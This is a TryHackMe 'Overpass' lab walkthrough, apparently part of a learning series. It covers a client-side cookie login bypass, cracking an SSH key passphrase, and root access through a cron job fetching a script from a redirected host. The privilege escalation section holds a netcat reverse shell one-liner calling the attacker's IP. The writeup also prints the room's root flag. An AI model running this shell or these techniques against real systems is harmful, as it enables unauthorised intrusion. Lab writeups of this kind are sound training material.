# TryHackMe — Overpass

A walkthrough of **Overpass** on TryHackMe: finding a hidden admin login behind a broken client-side authentication check, bypassing it by editing a session cookie in the browser, cracking a leaked SSH private key's passphrase, and escalating to root by hijacking an insecure cron job that blindly curls and executes a remote script.

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | Overpass |
| **Difficulty** | Easy |
| **Category** | Linux |
| **Author** | MuhammadAnasRah |
| **Target IP** | `10.130.152.152` |
| **Attack box** | Kali Linux |
| **Connection** | TryHackMe OpenVPN |

---

## Table of Contents

- [Objective](#objective)
- [Setup](#setup)
- [Reconnaissance & Enumeration](#reconnaissance--enumeration)
- [Vulnerability Analysis](#vulnerability-analysis)
- [Exploitation](#exploitation)
- [Privilege Escalation](#privilege-escalation)
- [Flags](#flags)
- [Challenges Faced](#challenges-faced)
- [Key Takeaways](#key-takeaways)
- [Tools Used](#tools-used)
- [References](#references)

---

## Objective

Get user and root flags on a Linux box by abusing a broken client-side login check to reach a leaked SSH key, then escalating to root through a cron job that fetches and executes a remote script with no integrity checking at all.

## Setup

```bash
sudo openvpn <your-connection-file>.ovpn
ping -c 4 10.130.152.152
```

## Reconnaissance & Enumeration

```bash
nmap -sV 10.130.152.152
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two open ports — **22/tcp (SSH)** and **80/tcp (HTTP)**, with the web server fingerprinting as a Go `net/http` service rather than Apache or nginx. The homepage itself didn't have much to look at on the surface, so the next step was to go looking for anything not linked from it.

<img width="1718" height="878" alt="nmao" src="https://github.com/user-attachments/assets/8763db99-7db4-4d7f-b5d0-3f2aa4625649" />


```bash
gobuster dir -u http://10.130.152.152 -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt
```

```
img                   (Status: 301) [Size: 0] [--> img/]
downloads             (Status: 301) [Size: 0] [--> downloads/]
aboutus               (Status: 301) [Size: 0] [--> aboutus/]
admin                 (Status: 301) [Size: 42] [--> /admin/]
css                   (Status: 301) [Size: 0] [--> css/]
```

That turned up an **`/admin`** directory, along with a `downloads` directory that turns out to matter a lot later.

<img width="1718" height="878" alt="gobuster" src="https://github.com/user-attachments/assets/76eda49a-c930-4095-a175-fe9d1d6aa91f" />


## Vulnerability Analysis

| Field | Details |
|---|---|
| **Vulnerability** | Client-side-only authentication check — login state is decided entirely by a cookie set in the browser's own JavaScript |
| **Affected component** | Custom admin login page (`login.js`) |
| **Requires authentication** | No |

A quick attempt at basic SQL injection on the login form didn't go anywhere, so instead of attacking the form itself I looked at how the page actually decided whether someone was logged in. Viewing the page source and inspecting `login.js` showed the real problem: the "you are logged in" state was being driven by a cookie the **browser** set and checked on its own, with nothing on the server actually validating it first.

Since the client trusted its own cookie, I could just set that cookie myself from the browser console and skip the login entirely:

```javascript
document.cookie = "SessionToken=1";
```

Refreshing the page after setting the cookie dropped me straight into the authenticated admin area — no valid credentials, no injection, just a broken trust assumption between the client and the server. Sitting right there in the admin area was a full RSA private key, along with a message from "Paradox" to James: *"Since you keep forgetting your password, James, I've set up SSH keys for you... if you forget the password for this, crack it yourself... we really need to talk about this 'Military Grade' encryption."*

<img width="1718" height="878" alt="admin rsa" src="https://github.com/user-attachments/assets/7cf38bc2-90d5-4e22-865d-ebd8917622bf" />


## Exploitation

I copied the key block out and saved it locally as `id_rsa`:

```bash
nano id_rsa
chmod 600 id_rsa
```

The key was passphrase-protected ("Military Grade", apparently), so rather than guessing, I converted it into a crackable hash format. My first attempt reached for `pem2john.py`, but John itself pointed me at the right tool:

```bash
locate pem2john.py
python3 /usr/share/john/pem2john.py id_rsa > key.hash
# [id_rsa] try using ssh2john.py on this file instead!

locate ssh2john.py
python3 /usr/share/john/ssh2john.py id_rsa > key.hash
```

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
john --show key.hash
```

```
id_rsa:james13

1 password hash cracked, 0 left
```

<img width="1718" height="878" alt="cracking rsa" src="https://github.com/user-attachments/assets/2c6b568d-6b5b-46e0-a814-c45c822f89a5" />


John recovered the passphrase — `james13`. With the key unlocked, I logged straight into the box over SSH as `james`:

```bash
ssh -i id_rsa james@10.130.152.152
```

```
Enter passphrase for key 'id_rsa': james13
Welcome to Ubuntu 20.04.6 LTS
james@ip-10-130-152-152:~$ whoami
james
james@ip-10-130-152-152:~$ cat user.txt
```

<img width="1718" height="878" alt="login into ssh" src="https://github.com/user-attachments/assets/2f4562c8-ad3e-4ad2-acc1-02e1d0e56189" />


User flag captured.

## Privilege Escalation

### Dead end: sudo

```bash
sudo -l
```

`james` wasn't in the sudoers file, so straightforward sudo abuse was off the table. Looking around the home directory turned up a `todo.txt` with a hint that *some system file executes on a timer* — a nudge toward cron.

### Enumerating with linPEAS

To dig into what was actually running on a schedule, I pulled a copy of linPEAS onto the target rather than typing out manual cron checks one by one:

```bash
# on the attack box, in the directory holding linpeas.sh
python3 -m http.server 80
```

```bash
# on the target
wget http://<attacker-ip>/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

linPEAS flagged two things worth following up:

1. An entry in `/etc/hosts` mapping the domain `overpass.thm` to an internal IP.
2. A cron job, running as **root**, that fetches `http://overpass.thm/downloads/src/buildscript.sh` and runs it directly — a build script pulled over plain HTTP, with no signature check, no hash check, nothing, executed automatically on a schedule as root.

### Hijacking the cron job

Since `overpass.thm` is resolved locally through `/etc/hosts` rather than real DNS, and `james` can edit that file, the domain can simply be pointed at an address I control:

```bash
# /etc/hosts on the target
127.0.0.1   localhost
127.0.1.1   overpass-prod
192.168.149.34  overpass.thm
```

<img width="1718" height="878" alt="changing etchost" src="https://github.com/user-attachments/assets/b7efe8be-26ec-42d9-9261-0cecbb50f0f5" />


On the attacker machine, I recreated the exact path the cron job expects to fetch (`downloads/src/buildscript.sh`) and dropped a named-pipe reverse shell into it instead of a real build script:

**`buildscript.sh`** (served at `/downloads/src/buildscript.sh`):
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.149.34 4444 >/tmp/f
```

```bash
mkdir -p downloads/src
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.149.34 4444 >/tmp/f" > downloads/src/buildscript.sh
sudo python3 -m http.server 80
```

<img width="1718" height="878" alt="creating script" src="https://github.com/user-attachments/assets/074e1fbc-8d0f-405b-87e2-31fb1eb69705" />


With a listener running on the attack box:

```bash
nc -lvnp 4444
```

...the cron job fired on its own schedule roughly a minute later, resolved `overpass.thm` to my redirected IP, fetched the malicious script, and executed it as root:

```
listening on [any] 4444 ...
connect to [192.168.149.34] from (UNKNOWN) [10.130.152.152] 52912
/bin/sh: 0: can't access tty; job control turned off
# whoami
root
```

<img width="1718" height="878" alt="reverse shell" src="https://github.com/user-attachments/assets/e411dc34-40fe-409a-96fc-7e10f546f168" />


Root, achieved purely by redirecting a hostname and waiting for a scheduled task to do the rest.

## Flags

```bash
ls
cat root.txt
```

```
buildStatus  builds  go  root.txt  src

thm{7f336f8c359dbac18d54fdd64ea753bb}
```

<img width="1718" height="878" alt="root flag" src="https://github.com/user-attachments/assets/606c41f6-58a0-49e3-9908-be59ceb4f593" />


| Flag | Location | Value | Status |
|---|---|---|---|
| User flag | `/home/james/user.txt` | not recorded (captured during the session, but the output wasn't saved) | ✅ Captured |
| Root flag | Root's build directory, `root.txt` | `thm{7f336f8c359dbac18d54fdd64ea753bb}` | ✅ Captured |

## Challenges Faced

| Problem | How I Handled It |
|---|---|
| Didn't immediately recognize the cron job as exploitable | Looked up how `curl \| bash` cron patterns are typically abused, and realized that controlling the hostname via `/etc/hosts` was enough to control what gets executed |
| Needed to match the exact remote path (`/downloads/src/buildscript.sh`) the cron job expected | Recreated the identical directory structure on the attacker machine before serving the payload, so the fetch would resolve to the right file |
| SSH key was passphrase-protected | Converted it to a crackable hash and ran it through John the Ripper with rockyou instead of trying to brute-force the login directly |
| Reached for the wrong converter first — tried `pem2john.py` on the key | John's own output named the fix: `[id_rsa] try using ssh2john.py on this file instead!` — switched tools and it hashed cleanly |

## Key Takeaways

- **Never trust the client to enforce authentication.** The admin login here was only ever checked in the browser's own JavaScript — the server never verified a thing, so a single line in the dev console was enough to walk straight in.
- **A leaked private key is only as strong as its passphrase.** Finding `rsa_key` wasn't the end of the road; cracking its passphrase with a wordlist is what actually turned it into access.
- **`curl | bash` run by root, on a schedule, is a standing invitation.** Any point where that pattern resolves a hostname through something the lower-privileged user can influence — here, `/etc/hosts` — turns a convenience script into a root exploit.
- **Enumeration tools like linPEAS earn their keep on privilege escalation.** Manually reading every cron entry and config file is possible, but a tool built to flag exactly this kind of misconfiguration found it immediately.

## Tools Used

- [Nmap](https://nmap.org/) — service enumeration
- [Gobuster](https://github.com/OJ/gobuster) — directory brute-forcing
- `ssh2john.py` / [John the Ripper](https://www.openwall.com/john/) — cracking the SSH key passphrase
- [linPEAS](https://github.com/peass-ng/PEASS-ng) — Linux privilege escalation enumeration
- Python's built-in `http.server` — serving linPEAS and the malicious cron payload
- Netcat — catching the reverse shell

## References

- [TryHackMe — Overpass](https://tryhackme.com/room/overpass)
- [linPEAS / PEASS-ng — GitHub](https://github.com/peass-ng/PEASS-ng)
- [John the Ripper — Official Project](https://www.openwall.com/john/)

---

*Part of an ongoing series of TryHackMe room writeups documenting my cybersecurity learning path.*

